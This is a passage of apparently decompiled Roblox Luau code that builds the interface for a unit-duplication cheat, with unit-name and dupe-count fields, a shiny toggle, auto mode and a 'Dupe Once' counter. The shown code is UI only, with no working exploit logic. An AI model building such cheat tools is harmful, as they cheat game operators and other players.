uiCorner3 = Instance.new("UICorner")
uiCorner3.CornerRadius = UDim.new(0, 7)
uiCorner3.Parent = textLabel2
func1(textLabel2, Color3.fromRGB(34, 38, 48))
func2(textLabel2, 8, 8)
frame2 = Instance.new("Frame")
uDim24 = UDim2.new(1, -20, 1, -86)
v31 = UDim2.fromOffset(10, 80)
frame2.Size = uDim24
frame2.Position = v31
frame2.BackgroundTransparency = 1
frame2.ZIndex = 3
frame2.Parent = frame
uiListLayout = Instance.new("UIListLayout")
uDim = UDim.new(0, 7)
LayoutOrder = Enum.SortOrder.LayoutOrder
uiListLayout.Padding = uDim
uiListLayout.SortOrder = LayoutOrder
uiListLayout.Parent = frame2

function func4(layoutOrder, text, placeholderText, textSize)
	local frame = Instance.new("Frame")
	local uDim2 = UDim2.new(1, 0, 0, 36)
	local color = Color3.fromRGB(16, 18, 24)
	frame.LayoutOrder = layoutOrder
	frame.Size = uDim2
	frame.BackgroundColor3 = color
	frame.BorderSizePixel = 0
	frame.ZIndex = 4
	frame.Parent = frame2
	local uiCorner = Instance.new("UICorner")
	uiCorner.CornerRadius = UDim.new(0, 8)
	uiCorner.Parent = frame
	func1(frame, Color3.fromRGB(36, 40, 52))
	local textLabel = Instance.new("TextLabel")
	local uDim21 = UDim2.new(0, 68, 1, 0)
	local v1 = UDim2.fromOffset(8, 0)
	local color1 = Color3.fromRGB(185, 191, 206)
	local GothamBold = Enum.Font.GothamBold
	local Left = Enum.TextXAlignment.Left
	textLabel.Size = uDim21
	textLabel.Position = v1
	textLabel.BackgroundTransparency = 1
	textLabel.Text = text
	textLabel.TextColor3 = color1
	textLabel.TextSize = 10
	textLabel.Font = GothamBold
	textLabel.TextXAlignment = Left
	textLabel.ZIndex = 5
	textLabel.Parent = frame
	local textBox = Instance.new("TextBox")
	local uDim22 = UDim2.new(1, -82, 0, 26)
	local uDim23 = UDim2.new(0, 76, 0.5, -13)
	local color2 = Color3.fromRGB(10, 11, 15)
	local color3 = Color3.fromRGB(110, 116, 132)
	local color4 = Color3.fromRGB(246, 248, 252)
	local GothamBold1 = Enum.Font.GothamBold
	local AtEnd = Enum.TextTruncate.AtEnd
	local Left1 = Enum.TextXAlignment.Left
	textBox.Size = uDim22
	textBox.Position = uDim23
	textBox.BackgroundColor3 = color2
	textBox.Text = ""
	textBox.PlaceholderText = placeholderText
	textBox.PlaceholderColor3 = color3
	textBox.TextColor3 = color4
	textBox.TextSize = textSize
	textBox.Font = GothamBold1
	textBox.ClearTextOnFocus = false
	textBox.TextTruncate = AtEnd
	textBox.TextXAlignment = Left1
	textBox.BorderSizePixel = 0
	textBox.ZIndex = 5
	textBox.Parent = frame
	local uiCorner1 = Instance.new("UICorner")
	uiCorner1.CornerRadius = UDim.new(0, 6)
	uiCorner1.Parent = textBox
	func1(textBox, Color3.fromRGB(54, 60, 78))
	func2(textBox, 6, 6)
	return textBox
end

func4(1, "Unit Name", "Enter unit name (If shiny click the shiny toggle)", 9)
func4(2, "Dupe Target", "Enter count...", 10)
frame3 = Instance.new("Frame")
uDim25 = UDim2.new(1, 0, 0, 34)
color7 = Color3.fromRGB(16, 18, 24)
frame3.LayoutOrder = 3
frame3.Size = uDim25
frame3.BackgroundColor3 = color7
frame3.BorderSizePixel = 0
frame3.ZIndex = 4
frame3.Parent = frame2
uiCorner4 = Instance.new("UICorner")
uiCorner4.CornerRadius = UDim.new(0, 8)
uiCorner4.Parent = frame3
func1(frame3, Color3.fromRGB(36, 40, 52))
textLabel3 = Instance.new("TextLabel")
uDim26 = UDim2.new(1, -66, 1, 0)
v32 = UDim2.fromOffset(8, 0)
color8 = Color3.fromRGB(218, 223, 236)
enum1 = Enum
GothamBold2 = enum1.Font.GothamBold
Left2 = enum1.TextXAlignment.Left
textLabel3.Size = uDim26
textLabel3.Position = v32
textLabel3.BackgroundTransparency = 1
textLabel3.Text = "Shiny Unit"
textLabel3.TextColor3 = color8
textLabel3.TextSize = 10
textLabel3.Font = GothamBold2
textLabel3.TextXAlignment = Left2
textLabel3.ZIndex = 5
textLabel3.Parent = frame3
textButton1 = Instance.new("TextButton")
v33 = UDim2.fromOffset(42, 20)
uDim27 = UDim2.new(1, -50, 0.5, -10)
color9 = Color3.fromRGB(26, 29, 38)
textButton1.Size = v33
textButton1.Position = uDim27
textButton1.BackgroundColor3 = color9
textButton1.Text = ""
textButton1.AutoButtonColor = false
textButton1.BorderSizePixel = 0
textButton1.ZIndex = 5
textButton1.Parent = frame3
uiCorner5 = Instance.new("UICorner")
uiCorner5.CornerRadius = UDim.new(0, 999)
uiCorner5.Parent = textButton1
v34 = func1(textButton1, Color3.fromRGB(58, 64, 82))
frame4 = Instance.new("Frame")
v35 = UDim2.fromOffset(14, 14)
uDim28 = UDim2.new(0, 3, 0.5, -7)
color10 = Color3.fromRGB(168, 174, 190)
frame4.Size = v35
frame4.Position = uDim28
frame4.BackgroundColor3 = color10
frame4.BorderSizePixel = 0
frame4.ZIndex = 6
frame4.Parent = textButton1
uiCorner6 = Instance.new("UICorner")
uiCorner6.CornerRadius = UDim.new(0, 999)
uiCorner6.Parent = frame4
frame5 = Instance.new("Frame")
uDim29 = UDim2.new(1, 0, 0, 36)
frame5.LayoutOrder = 4
frame5.Size = uDim29
frame5.BackgroundTransparency = 1
frame5.ZIndex = 4
frame5.Parent = frame2
textButton2 = Instance.new("TextButton")
uDim210 = UDim2.new(0.44, -3, 1, 0)
color11 = Color3.fromRGB(22, 25, 34)
color12 = Color3.fromRGB(210, 215, 228)
GothamBold3 = Enum.Font.GothamBold
textButton2.Size = uDim210
textButton2.BackgroundColor3 = color11
textButton2.Text = "Auto: OFF"
textButton2.TextColor3 = color12
textButton2.TextSize = 10
textButton2.Font = GothamBold3
textButton2.AutoButtonColor = false
textButton2.BorderSizePixel = 0
textButton2.ZIndex = 5
textButton2.Parent = frame5
uiCorner7 = Instance.new("UICorner")
uiCorner7.CornerRadius = UDim.new(0, 8)
uiCorner7.Parent = textButton2
v36 = func1(textButton2, Color3.fromRGB(54, 60, 78))
textButton3 = Instance.new("TextButton")
uDim211 = UDim2.new(0.56, -3, 1, 0)
uDim212 = UDim2.new(0.44, 3, 0, 0)
color13 = Color3.fromRGB(238, 241, 248)
color14 = Color3.fromRGB(11, 13, 18)
GothamBold4 = Enum.Font.GothamBold
textButton3.Size = uDim211
textButton3.Position = uDim212
textButton3.BackgroundColor3 = color13
textButton3.Text = "Dupe Once (0)"
textButton3.TextColor3 = color14
textButton3.TextSize = 10
textButton3.Font = GothamBold4
textButton3.AutoButtonColor = false
textButton3.BorderSizePixel = 0
textButton3.ZIndex = 5
textButton3.Parent = frame5
uiCorner8 = Instance.new("UICorner")
uiCorner8.CornerRadius = UDim.new(0, 8)
uiCorner8.Parent = textButton3
textButton1.MouseButton1Click:Connect(function()
	flag1 = not flag1
	local v1 = func3
	local frame4Ref = frame4
	local tbl = {}
	local uDim2, color, v2, textButton1Ref, tbl1, color1, v3, v4, tbl2, color2

	if flag1 then
		uDim2 = UDim2.new(1, -17, 0.5, -7)
		if uDim2 then
			tbl.Position = uDim2

			if flag1 then
				color = Color3.fromRGB(11, 13, 18)
				if color then
					tbl.BackgroundColor3 = color
					v1(frame4Ref, tbl)
					v2 = func3
					textButton1Ref = textButton1
					tbl1 = {}

					if flag1 then
						color1 = Color3.fromRGB(238, 241, 248)
						if color1 then
							tbl1.BackgroundColor3 = color1
							v2(textButton1Ref, tbl1)
							v3 = func3
							v4 = v34
							tbl2 = {}

							if flag1 then
								color2 = Color3.fromRGB(238, 241, 248)
								if color2 then
									tbl2.Color = color2
									v3(v4, tbl2)
									return
								end
							end

							color2 = Color3.fromRGB(58, 64, 82)
							tbl2.Color = color2
							v3(v4, tbl2)
							return
						end
					end

					color1 = Color3.fromRGB(26, 29, 38)
					tbl1.BackgroundColor3 = color1
					v2(textButton1Ref, tbl1)
					v3 = func3
					v4 = v34
					tbl2 = {}

					if flag1 then
						color2 = Color3.fromRGB(238, 241, 248)
						if color2 then
							tbl2.Color = color2
							v3(v4, tbl2)
							return
						end
					end

					color2 = Color3.fromRGB(58, 64, 82)
					tbl2.Color = color2
					v3(v4, tbl2)
					return
				end
			end

			color = Color3.fromRGB(168, 174, 190)
			tbl.BackgroundColor3 = color
			v1(frame4Ref, tbl)
			v2 = func3
			textButton1Ref = textButton1
			tbl1 = {}

			if flag1 then
				color1 = Color3.fromRGB(238, 241, 248)
				if color1 then
					tbl1.BackgroundColor3 = color1
					v2(textButton1Ref, tbl1)
					v3 = func3
					v4 = v34
					tbl2 = {}

					if flag1 then
						color2 = Color3.fromRGB(238, 241, 248)
						if color2 then
							tbl2.Color = color2
							v3(v4, tbl2)
							return
						end
					end

					color2 = Color3.fromRGB(58, 64, 82)
					tbl2.Color = color2
					v3(v4, tbl2)
					return
				end
			end

			color1 = Color3.fromRGB(26, 29, 38)
			tbl1.BackgroundColor3 = color1
			v2(textButton1Ref, tbl1)
			v3 = func3
			v4 = v34
			tbl2 = {}

			if flag1 then
				color2 = Color3.fromRGB(238, 241, 248)
				if color2 then
					tbl2.Color = color2
					v3(v4, tbl2)
					return
				end
			end

			color2 = Color3.fromRGB(58, 64, 82)
			tbl2.Color = color2
			v3(v4, tbl2)
			return
		end
	end

	uDim2 = UDim2.new(0, 3, 0.5, -7)
	tbl.Position = uDim2

	if flag1 then
		color = Color3.fromRGB(11, 13, 18)
		if color then
			tbl.BackgroundColor3 = color
			v1(frame4Ref, tbl)
			v2 = func3
			textButton1Ref = textButton1
			tbl1 = {}

			if flag1 then
				color1 = Color3.fromRGB(238, 241, 248)
				if color1 then
					tbl1.BackgroundColor3 = color1
					v2(textButton1Ref, tbl1)
					v3 = func3
					v4 = v34
					tbl2 = {}

					if flag1 then
						color2 = Color3.fromRGB(238, 241, 248)
						if color2 then
							tbl2.Color = color2
							v3(v4, tbl2)
							return
						end
					end

					color2 = Color3.fromRGB(58, 64, 82)
					tbl2.Color = color2
					v3(v4, tbl2)
					return
				end
			end

			color1 = Color3.fromRGB(26, 29, 38)
			tbl1.BackgroundColor3 = color1
			v2(textButton1Ref, tbl1)
			v3 = func3
			v4 = v34
			tbl2 = {}

			if flag1 then
				color2 = Color3.fromRGB(238, 241, 248)
				if color2 then
					tbl2.Color = color2
					v3(v4, tbl2)
					return
				end
			end

			color2 = Color3.fromRGB(58, 64, 82)
			tbl2.Color = color2
			v3(v4, tbl2)
			return
		end
	end

	color = Color3.fromRGB(168, 174, 190)
	tbl.BackgroundColor3 = color
	v1(frame4Ref, tbl)
	v2 = func3
	textButton1Ref = textButton1
	tbl1 = {}

	if flag1 then
		color1 = Color3.fromRGB(238, 241, 248)
		if color1 then
			tbl1.BackgroundColor3 = color1
			v2(textButton1Ref, tbl1)
			v3 = func3
			v4 = v34
			tbl2 = {}

			if flag1 then
				color2 = Color3.fromRGB(238, 241, 248)
				if color2 then
					tbl2.Color = color2
					v3(v4, tbl2)
					return
				end
			end

			color2 = Color3.fromRGB(58, 64, 82)
			tbl2.Color = color2
			v3(v4, tbl2)
			return
		end
	end

	color1 = Color3.fromRGB(26, 29, 38)
	tbl1.BackgroundColor3 = color1
	v2(textButton1Ref, tbl1)
	v3 = func3
	v4 = v34
	tbl2 = {}

	if flag1 then
		color2 = Color3.fromRGB(238, 241, 248)
		if color2 then
			tbl2.Color = color2
			v3(v4, tbl2)
			return
		end
	end

	color2 = Color3.fromRGB(58, 64, 82)
	tbl2.Color = color2
	v3(v4, tbl2)
end)
textButton3.MouseButton1Click:Connect(function()
	num = num + 1
	textButton3.Text = "Dupe Once (" .. tostring(num) .. ")"
end)
textButton2.MouseButton1Click:Connect(function()
	flag = not flag
	textButton2.Text = flag and "Auto: ON" or "Auto: OFF"
	local v1 = func3
	local textButton2Ref = textButton2
	local tbl = {}
	local color, color1, v2, v3, tbl1, color2

	if flag then
		color = Color3.fromRGB(238, 241, 248)
		if color then
			tbl.BackgroundColor3 = color

			if flag then
				color1 = Color3.fromRGB(11, 13, 18)
				if color1 then
					tbl.TextColor3 = color1
					v1(textButton2Ref, tbl)
					v2 = func3
					v3 = v36
					tbl1 = {}

					if flag then
						color2 = Color3.fromRGB(238, 241, 248)
						if color2 then
							tbl1.Color = color2
							v2(v3, tbl1)
							return
						end
					end

					color2 = Color3.fromRGB(54, 60, 78)
					tbl1.Color = color2
					v2(v3, tbl1)
					return
				end
			end

			color1 = Color3.fromRGB(210, 215, 228)
			tbl.TextColor3 = color1
			v1(textButton2Ref, tbl)
			v2 = func3
			v3 = v36
			tbl1 = {}

			if flag then
				color2 = Color3.fromRGB(238, 241, 248)
				if color2 then
					tbl1.Color = color2
					v2(v3, tbl1)
					return
				end
			end

			color2 = Color3.fromRGB(54, 60, 78)
			tbl1.Color = color2
			v2(v3, tbl1)
			return
		end
	end

	color = Color3.fromRGB(22, 25, 34)
	tbl.BackgroundColor3 = color

	if flag then
		color1 = Color3.fromRGB(11, 13, 18)
		if color1 then
			tbl.TextColor3 = color1
			v1(textButton2Ref, tbl)
			v2 = func3
			v3 = v36
			tbl1 = {}

			if flag then
				color2 = Color3.fromRGB(238, 241, 248)
				if color2 then
					tbl1.Color = color2
					v2(v3, tbl1)
					return
				end
			end

			color2 = Color3.fromRGB(54, 60, 78)
			tbl1.Color = color2
			v2(v3, tbl1)
			return
		end
	end

	color1 = Color3.fromRGB(210, 215, 228)
	tbl.TextColor3 = color1
	v1(textButton2Ref, tbl)
	v2 = func3
	v3 = v36
	tbl1 = {}

	if flag then
		color2 = Color3.fromRGB(238, 241, 248)
		if color2 then
			tbl1.Color = color2
			v2(v3, tbl1)
			return
		end
	end

	color2 = Color3.fromRGB(54, 60, 78)
	tbl1.Color = color2
	v2(v3, tbl1)
end)

function func5(arg1, arg2, arg3)
	local flag = false
	local flag1 = false
	local Position
	local Position1
	arg1.InputBegan:Connect(function(input)
		if input.UserInputType ~= Enum.UserInputType.MouseButton1 then
			if input.UserInputType ~= Enum.UserInputType.Touch then
				return
			end
		end
		flag, flag1, Position, Position1 = true, false, input.Position, arg2.Position
	end)
	v9.InputEnded:Connect(function(input)
		if input.UserInputType ~= Enum.UserInputType.MouseButton1 then
			if input.UserInputType ~= Enum.UserInputType.Touch then
				return
			end
		end
		if flag then
			flag = false
			if not flag1 then
				if arg3 then
					arg3()
				end
			end
		end
	end)
	v9.InputChanged:Connect(function(input)
		if flag then
			if Position then
				if Position1 then
					if input.UserInputType ~= Enum.UserInputType.MouseMovement then
						if input.UserInputType ~= Enum.UserInputType.Touch then
							return
						end
					end

					local v1 = input.Position - Position

					if 6 < v1.Magnitude then
						flag1 = true
					end

					arg2.Position = UDim2.new(
						0.5,
						Position1.X.Offset + v1.X,
						0.5,
						Position1.Y.Offset + v1.Y
					)
				end
			end
		end
	end)
end

func5(
	frame1,
	frame,
	function()
		imageButton.Position = frame.Position
		frame.Visible = false
		imageButton.Visible = true
	end
)
func5(
	imageButton,
	imageButton,
	function()
		frame.Position = imageButton.Position
		imageButton.Visible = false
		frame.Visible = true
	end
)
